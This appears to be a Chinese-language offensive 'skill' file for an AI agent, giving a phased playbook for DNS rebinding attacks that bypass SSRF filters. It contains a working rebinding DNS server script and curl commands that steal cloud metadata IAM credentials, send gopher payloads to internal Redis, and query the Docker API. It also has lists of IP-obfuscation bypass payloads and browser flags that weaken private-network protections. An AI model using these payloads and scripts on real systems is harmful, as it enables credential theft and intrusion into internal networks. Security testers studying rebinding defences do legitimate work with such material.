---
disable-model-invocation: true
name: hs-fujiang-aboutsecurity-skills-recon-dns-rebinding-attack-skill
description: "DNS 重绑定攻击（DNS Rebinding）｜DNS 重绑定：用短 TTL 与两次解析时间差让校验看到公网 IP、连接落到内网，打 Redis 与云元数据。 当 SSRF 只做一次解析校验、内网直连被域名黑名单拦截时使用此 Skill。"
metadata:
  tags: "dns,重绑定攻击,rebinding,fujiang,aboutsecurity,skills,recon,dns-rebinding-attack,skill,md,重绑定,用短,ttl,与两次解析时间差让校验看到公网,ip,连接落到内网,redis,与云元数据,ssrf,只做一次解析校验"
  category: "fujiang"
---

# DNS 重绑定攻击（DNS Rebinding）

## 核心结论

- 本质是 **TOCTOU**：应用在「校验阶段」解析一次域名、在「连接阶段」再解析一次，两次结果可以不同。
- 三个必要条件同时成立：① 目标按域名请求而非按已解析 IP；② 校验与连接之间会重新解析（或缓存已过期）；③ 没有二次 IP 白名单校验。
- 与 SSRF 的关系：重绑定是 SSRF 过滤器的绕过手段，不是独立漏洞；没有 SSRF 点时只能打浏览器侧。
- 判据：**服务端第二次请求真的到达内网**——内网响应内容回流（`redis_version`、`AccessKeyId`），或抓包看到 `dst` 为内网地址。
- 成本低：一个域名 + 一台公网 VPS + 30 行 Python。

## 适用判定

| 信号 | 判定 | 下一步 |
|------|------|--------|
| SSRF 参数能填域名，黑名单只拦 `127.0.0.1`、`localhost` | 字符串级过滤，重绑定高概率有效 | Phase 1 探解析次数 |
| 报错含 `getaddrinfo`、`UnknownHostException`、`Name or service not known` | 走系统解析器，行为可预测 | Phase 1 |
| 填域名后响应延迟接近 DNS 超时（5s） | 解析确实发生 | Phase 1 |
| 填 `127.0.0.1.nip.io` 能通 | 校验不看解析结果 | 直接用 IP 变形，跳过重绑定 |
| 填 `127.0.0.1.nip.io` 被拦、填 `example.com` 放行 | 校验发生在解析前 | 重绑定首选目标 |
| 目标用固定 IP 连接池或 `curl --resolve` 预解析 | 解析结果被固化 | 转 `ssrf-methodology` 的其他绕过 |
| 响应里 `X-Forwarded-For` 与出口不一致 | 有前置代理 | 确认代理是否也做校验 |

## 原理：两阶段解析的时间窗

```text
t0  攻击者提交 url=http://rebind.attacker.example/
t1  校验层 DNS 查询 -> 203.0.113.99（攻击者 VPS）
    校验逻辑: "公网 IP, 通过"
t2  连接层再次 DNS 查询 -> TTL=0 已过期 -> 169.254.169.254 / 127.0.0.1
t3  TCP 建立到内网地址, 请求携带 Host: rebind.attacker.example
t4  内网服务（元数据/Redis/内部 API）响应 -> 应用把响应回显给攻击者
```

要点：
- **TTL=0** 让递归解析器不缓存（部分解析器有 60s 下限，见常见坑）。
- **应答序列**必须在「公网 IP」与「内网 IP」之间交替，交替次数要覆盖目标的重试次数。
- 校验层与连接层用同一解析器时靠 TTL 过期生效；用不同解析器时靠两次查询落到不同应答。

## 决策树

```text
入口: 存在 SSRF / 服务端按域名请求
├─ 直接填内网 IP / localhost 能成功?
│   ├─ 能 -> 无需重绑定, 转 ssrf-methodology
│   └─ 被拦 -> 判断拦截层级
├─ 拦截层级?
│   ├─ 字符串黑名单（拦 127.0.0.1/localhost/169.254）
│   │   ├─ 先试 IP 变形: 127.1 / 2130706433 / 0x7f000001 / [::ffff:127.0.0.1]
│   │   └─ 全被拦 -> 重绑定: 域名 + TTL=0 + 先公网后内网
│   ├─ 解析后 IP 校验（解析一次查是否内网）
│   │   └─ 重绑定主战场: 第一次公网过校验, 第二次落内网
│   └─ 解析后校验 + 连接前二次校验
│       └─ 极难绕过, 转协议走私/重定向路径
└─ 构造完成后
    ├─ dig 两次结果不同 -> 服务端验证
    │   ├─ 第二次到内网 -> 命中, 写 finding
    │   └─ 仍到公网 -> 连接池复用, 见常见坑
    └─ dig 两次相同 -> 递归解析器缓存, 换权威 NS 或换域名
```

## Phase 1：探测解析次数与时机

原理：先确认「存在第二次解析的机会」，再投入搭 DNS 的成本。用可控公网监听做基线探针。

```bash
# 攻击机: 起一个记录 Host 与来源 IP 的 HTTP 服务
python3 - <<'PY'
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        print("HIT", self.client_address, self.headers.get("Host"), self.path, flush=True)
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def log_message(self, *a): pass
HTTPServer(("0.0.0.0", 8000), H).serve_forever()
PY

# 目标侧提交（假设参数名为 url）
curl -s 'https://target.example/api/fetch?url=http://203.0.113.99:8000/probe1'
# 观察: 1 次 HIT = 只解析并连接一次; 2 次以上 = 有重试或二次请求

# 用通配 DNS 快速判定「校验是否看解析结果」
curl -s 'https://target.example/api/fetch?url=http://127.0.0.1.nip.io:8000/x'
curl -s 'https://target.example/api/fetch?url=http://169.254.169.254.nip.io/latest/meta-data/'
curl -s 'https://target.example/api/fetch?url=http://10.0.0.5.sslip.io:6379/'
```

判据：
- 命中 -> `127.0.0.1.nip.io` 被放行并触发请求，说明校验只看域名字符串，直接进 Phase 4。
- 未命中 -> 返回「内网地址已被拦截」，说明做了解析后 IP 校验，进 Phase 2。
- 误报识别：`nip.io` 可能被 WAF 域名黑名单拦掉，换 `sslip.io`、`xip.io`、`traefik.me` 再试。

## Phase 2：搭建权威 DNS 与委派

原理：需要一个「我完全控制应答」的域名，且 TTL 必须为 0。用 dnslib 起权威服务器，再把子域 NS 指过去。

```python
# rebind_dns.py —— 奇数次返回攻击者 IP, 偶数次返回内网 IP
from dnslib import RR, QTYPE, A
from dnslib.server import DNSServer, BaseResolver

ATTACKER_IP = "203.0.113.99"    # 你的 VPS
TARGET_IP   = "169.254.169.254" # 第二次要落的地址, 可换 127.0.0.1 / 10.0.0.5
DOMAIN      = "rebind.attacker.example"

class RebindResolver(BaseResolver):
    def __init__(self):
        self.hits = 0
    def resolve(self, request, handler):
        reply = request.reply()
        qname = str(request.q.qname).rstrip(".")
        if qname.endswith(DOMAIN):
            self.hits += 1
            ip = ATTACKER_IP if self.hits % 2 == 1 else TARGET_IP
            print(f"[{self.hits}] {qname} -> {ip} from {handler.client_address}", flush=True)
            reply.add_answer(RR(qname, QTYPE.A, rdata=A(ip), ttl=0))
        return reply

if __name__ == "__main__":
    DNSServer(RebindResolver(), port=53, address="0.0.0.0").start()
```

```bash
pip install dnslib
# 放行 53/udp 与 53/tcp（部分解析器强制 TCP 回退）
sudo ufw allow 53/udp; sudo ufw allow 53/tcp
sudo python3 rebind_dns.py &

# 域名侧委派（注册商或自建 zone）:
#   ns1.attacker.example.     A    203.0.113.99
#   rebind.attacker.example.  NS   ns1.attacker.example.

# 本地自测: 结果必须交替
dig @203.0.113.99 rebind.attacker.example A +short   # 203.0.113.99
dig @203.0.113.99 rebind.attacker.example A +short   # 169.254.169.254
dig @203.0.113.99 rebind.attacker.example A +short   # 203.0.113.99

# 公网递归解析器视角（确认 TTL=0 未被抬高）
dig @8.8.8.8 rebind.attacker.example A +noall +answer
dig @8.8.8.8 rebind.attacker.example A +noall +answer
```

现成工具（省去自写）：

```bash
# dns-rebind-toolkit: DNS + HTTP 一体
git clone https://github.com/brannondorsey/dns-rebind-toolkit.git /opt/drt
cd /opt/drt && python3 dns_rebind_server.py --ip 203.0.113.99 --port 53

# singularity: NCC Group 的自动化重绑定与 SSRF 场景平台
git clone https://github.com/nccgroup/singularity.git /opt/singularity
cd /opt/singularity && python3 singularity.py --rebind --lhost 203.0.113.99 --lport 8000
```

判据：
- 命中 -> 连续三次 `dig` 按 `203.0.113.99 / 169.254.169.254 / 203.0.113.99` 交替。
- 未命中 -> 结果固定：递归解析器抬高了最小 TTL，改成「每次查询返回随机内网 IP」提高命中率，或换权威 NS 域名。
- 误报识别：`dig +short` 可能命中本机缓存，始终带 `@权威IP` 或 `+trace` 确认应答来源。

## Phase 3：确认两次解析真的发生

原理：DNS 层交替是必要条件，服务端真的重连才是充分条件，两层证据都要留。

```bash
# 抓 DNS 查询与回连（看目标解析器来源 IP 与查询次数）
sudo tcpdump -i eth0 -n -vv 'port 53 or port 8000' -w /tmp/rebind.pcap
sudo tcpdump -i eth0 -n 'udp port 53' -A | grep -E 'rebind|A\?'

# 有回显时直接看内网响应：Redis 走 6379，元数据走 80
curl -s 'https://target.example/api/fetch?url=http://rebind.attacker.example:6379/INFO'
# 期望返回体含 redis_version / connected_clients

# 无回显时用时间差判定（内网端口开放 vs 关闭耗时可区分）
for i in 1 2 3 4 5; do
  curl -s -o /dev/null -w '%{time_total}\n' \
    'https://target.example/api/fetch?url=http://rebind.attacker.example:6379/'
done
```

判据：
- 命中 -> 抓包出现两次 A 查询，第二次之后紧接发往内网地址的 TCP SYN；或响应含内网服务特征串。
- 未命中 -> 只有一次查询：应用层缓存了解析结果或连接池复用了第一次的 socket，换域名继续。
- 误报识别：`redis_version` 也可能来自攻击者自己的 6379，必须确认 `dst` 是内网地址。

## Phase 4：打内网目标的具体流程

原理：重绑定只解决「连得上」，取数据还要按目标协议构造请求。

```bash
# A. 云元数据（第二次解析落 169.254.169.254，Host 头任意）
curl -s 'https://target.example/api/fetch?url=http://rebind.attacker.example/latest/meta-data/iam/security-credentials/'
curl -s 'https://target.example/api/fetch?url=http://rebind.attacker.example/latest/meta-data/iam/security-credentials/app-role'
# 阿里云 /latest/meta-data/ram/security-credentials/ ; 腾讯云 /latest/meta-data/cam/security-credentials/
# IMDSv2 需要先 PUT 拿 token（普通 GET 返回 401）
curl -s -X PUT 'https://target.example/api/fetch?url=http://rebind.attacker.example/latest/api/token' \
  -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'

# B. 内网 Redis（未授权 6379）：用 gopher 控制换行，构造完整 RESP
curl -s 'https://target.example/api/fetch?url=gopher://rebind.attacker.example:6379/_INFO%0d%0a'
curl -s 'https://target.example/api/fetch?url=gopher://rebind.attacker.example:6379/_CONFIG%20GET%20dir%0d%0a'

# C. 内网 HTTP 管理面（Host 由请求方决定，需目标支持自定义 Host）
curl -s 'https://target.example/api/fetch?url=http://rebind.attacker.example:8080/actuator/env'
curl -s 'https://target.example/api/fetch?url=http://rebind.attacker.example:2375/containers/json'
```

| 内网靶标 | 端口 | 判据字符串 | 后续 skill |
|----------|------|------------|------------|
| 云元数据 | 80 | `AccessKeyId`、`security-credentials` | `cloud-metadata` → `cloud-aksk-exploit` |
| Redis | 6379 | `redis_version`、`connected_clients` | `redis-attack` |
| Docker API | 2375 | `"Image"`、`"Names"` | `docker-pentesting` |
| K8s API | 6443 / 8080 | `"kind": "PodList"` | `k8s-container-escape` |
| etcd / Consul | 2379 / 8500 | `"cluster"`、`"KV"` | `internal-recon` |
| Jenkins | 8080 | `X-Jenkins`、`Jenkins` | `cicd-pipeline-attack` |
| Elasticsearch | 9200 | `"cluster_name"` | `elasticsearch-attack` |

判据：
- 命中 -> 返回体含上表判据字符串，且该串只可能来自内网服务。
- 未命中 -> 检查是否被 `Host` 校验挡住、或协议不对（Redis 需要 `gopher`/`dict`）。
- 误报识别：目标站自身错误页也会含 `Jenkins` 字样，取版本号、容器 id 等唯一值交叉验证。

## Phase 5：浏览器侧与已知限制

原理：浏览器侧重绑定用于打只监听 `127.0.0.1` 的本地服务（路由器后台、本地 IDE、本地 Agent）。现代浏览器加了缓存与私网访问限制，成功率低于服务端场景。

```bash
# Chrome: 放宽 DNS 缓存与私网访问（仅测试环境）
chrome.exe --host-resolver-rules="MAP rebind.attacker.example 203.0.113.99" \
  --disable-features=BlockInsecurePrivateNetworkRequests

# Firefox: about:config 里 network.dnsCacheExpiration 默认 60，可置 0
# 并关闭 network.dns.disablePrefetch = true
```

| 限制 | 行为 | 影响 |
|------|------|------|
| DNS 缓存最小值 | Chrome 对 TTL 有 60s 下限 | 一次页面加载内难以完成二次解析 |
| Socket 连接复用 | 同源复用已建连接，不再解析 | 首请求成功后都打旧 IP |
| DNS pinning | 早期 Chrome 固定 IP，现已弱化 | 现代 Chrome 主要靠缓存而非 pinning |
| Private Network Access | 公网页面请求私网前发 CORS 预检 | 新版本 Chrome 会拦截 |
| HTTP/2 连接合并 | 同证书多域名复用连接 | 重绑定域名与目标不同源，通常不触发 |

判据：
- 命中 -> 页面 JS 用 `fetch` 拿到本地服务响应（同源成功）。
- 未命中 -> 控制台报 `ERR_CONNECTION_REFUSED` 或 CORS 错误，说明复用了旧 IP 或被 PNA 拦截。
- 误报识别：响应可能来自浏览器缓存，用 `fetch(url, {cache: 'no-store'})` 复测。

## Phase 6：IP 变形替代方案

原理：多数过滤器只做字符串匹配，先把 IP 写成「解析器认、正则不认」的形式，往往比重绑定更快。

```bash
# 逐条替换 SSRF 参数里的 IP，观察是否放行
http://127.0.0.1/            # 基线, 通常被拦
http://127.1/                # 短写, inet_aton 接受
http://0.0.0.0/              # Linux 上等价 127.0.0.1
http://0/                    # 等价 0.0.0.0
http://2130706433/           # 十进制
http://0177.0.0.1/           # 八进制
http://0x7f000001/           # 十六进制整体
http://0x7f.0.0.1/           # 十六进制分段
http://[::ffff:127.0.0.1]/   # IPv6 映射
http://[::1]/                # IPv6 回环
http://127.0.0.1.nip.io/     # 通配 DNS 指向回环
http://localtest.me/         # 固定解析到 127.0.0.1
```

```bash
# 批量测一遍，只保留返回内容非「拦截」提示的
for u in 'http://127.1/' 'http://2130706433/' 'http://0177.0.0.1/' 'http://0x7f000001/' \
         'http://0/' 'http://[::ffff:127.0.0.1]/' 'http://localtest.me/'; do
  enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$u")
  code=$(curl -s -o /tmp/o.$$ -w '%{http_code}' --max-time 6 "https://target.example/api/fetch?url=$enc")
  printf '%-28s %s %s\n' "$u" "$code" "$(head -c 60 /tmp/o.$$ | tr -d '\n')"
done
```

判据：
- 命中 -> 任一变形返回内网服务的真实内容（而非统一拦截文案）。
- 未命中 -> 全部返回拦截文案，说明过滤在 `inet_aton` 之后，转回 Phase 2 重绑定。
- 误报识别：`http://0/` 在部分容器里指向网关而非回环，用返回内容确认是哪台机器。

## 常见坑与误判

- **递归解析器抬高最小 TTL**：公共 DNS 常把 TTL=0 抬到 60s，两次查询拿到同一结果。对策是直接让目标用你的权威 NS，或每次返回不同内网 IP。
- **连接池复用（最常见失败原因）**：`Connection: keep-alive` 下客户端复用已建 socket，第二次请求不再解析。让第一次请求指向会主动关连接的端口，或等空闲超时后再发。
- **固定 IP 的连接池**：Java `InetAddress` 默认缓存 30s（`networkaddress.cache.ttl`），Go `http.Transport` 复用连接。这类目标重绑定基本无效，改打重定向或 `gopher`。
- **应用层 DNS 缓存**：Node `dns.lookup` 走系统缓存，Python `requests` 新建连接才解析，同一 payload 在不同栈结果相反。
- **WAF 二次校验**：部分 WAF 在响应阶段检查 body 是否含内网特征，重绑定成功也会被拦。用压缩、分块或二进制协议绕开文本检测。
- **IMDSv2 需要两步**：新版 AWS 直接 GET 返回 401，必须先 PUT 拿 token 再带 `X-aws-ec2-metadata-token`。
- **元数据服务要求特定 Header**：GCP 要 `Metadata-Flavor: Google`，Azure 要 `Metadata: true`。重绑定改不了 header，需要 SSRF 点本身支持自定义头。
- **公网权威 DNS 的 53 端口被云厂商限制**：先用 `dig @your-ip` 从外网验证；必要时换端口并在 NS 记录里带上（部分注册商不支持）。
- **`0.0.0.0` 行为随内核**：Linux 上连 `0.0.0.0` 等价连 `127.0.0.1`，Windows 上可能直接失败，按目标 OS 选变形。
- **抓包位置选错**：在 VPS 上抓 `port 53` 只看到解析器到你的查询，看不到目标到内网的连接，证据要取内网侧或响应内容。

## 与其他 Skill 的衔接

- 前置：`ssrf-methodology`（先确认 SSRF 点与过滤层级）、`dns-pentesting`（DNS 基础设施）、`cloud-metadata`（元数据端点清单）。
- 并行：`cdn-origin-ip-discovery`（同依赖解析行为）、`http-host-header-attacks`、`network-poisoning-attack`。
- 后续：云凭据接 `cloud-aksk-exploit` / `cloud-iam-audit`；Redis 接 `redis-attack`；内网 HTTP 接 `internal-recon` 与 `lateral-movement`。
- 报告：`report-generate`（SSRF + 重绑定按「可访问内网/凭据泄露」定级，high 起步）。

## 参考

- RFC 1034 / 1035：DNS 的 TTL 与缓存语义，解释「TTL=0 仍可能被缓存」。
- `dnslib` 文档：`BaseResolver`、`RR`、`QTYPE.A` 用法。
- `dns-rebind-toolkit`（brannondorsey）与 `singularity`（NCC Group）：重绑定服务端与浏览器侧攻击平台。
- OWASP：SSRF Prevention Cheat Sheet（解析后校验、连接前二次校验的正确做法）。
